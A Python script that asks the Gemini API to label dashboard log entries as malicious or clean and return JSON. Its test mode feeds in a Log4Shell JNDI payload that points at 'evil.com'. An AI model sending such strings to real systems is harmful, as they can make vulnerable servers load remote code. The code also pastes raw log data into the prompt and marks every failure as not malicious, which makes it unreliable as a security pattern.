import os
import json
import google.generativeai as genai
from dotenv import load_dotenv

# 1. Load secret variables from .env file
load_dotenv()

# 2. Configure API Key
api_key = os.getenv("GEMINI_API_KEY")

if not api_key:
    print("WARNING: API key not found. Check your .env file.")
else:
    genai.configure(api_key=api_key)

def ask_gemini(threat_pattern):
    """
    Analyzes log data from Dashboard.
    Returns a JSON formatted string.
    """
    if not api_key:
        return json.dumps({
            "is_malicious": False,
            "type": "ERROR",
            "risk_level": "UNKNOWN",
            "explanation": "API Key (.env) not found."
        })

    try:
        model = genai.GenerativeModel('gemini-1.5-flash')

        prompt = f"""
        You are a senior cybersecurity expert. Analyze the following data packet.
        
        Data to Inspect: "{threat_pattern}"
        
        Please respond ONLY in the following JSON format (no Markdown or additional explanation):
        {{
            "is_malicious": true or false,
            "type": "Attack Type (e.g.: SQL Injection, XSS, RCE, Log4Shell etc.) or Clean",
            "risk_level": "CRITICAL, HIGH, MEDIUM or LOW",
            "explanation": "Brief explanation of why it is malicious or safe."
        }}
        """
        
        response = model.generate_content(prompt)
        text = response.text
        
        clean_text = text.replace("```json", "").replace("```", "").strip()
        
        try:
            json.loads(clean_text)
            return clean_text
        except json.JSONDecodeError:
            return json.dumps({
                "is_malicious": False,
                "type": "Unknown",
                "risk_level": "LOW",
                "explanation": f"AI Response Unreadable: {clean_text[:50]}..."
            })
            
    except Exception as e:
        return json.dumps({
            "is_malicious": False,
            "type": "API_ERROR",
            "risk_level": "LOW",
            "explanation": f"Connection error: {str(e)}"
        })

if __name__ == "__main__":
    print("Running in test mode...")
    test_payload = "${jndi:ldap://evil.com}"
    print(ask_gemini(test_payload))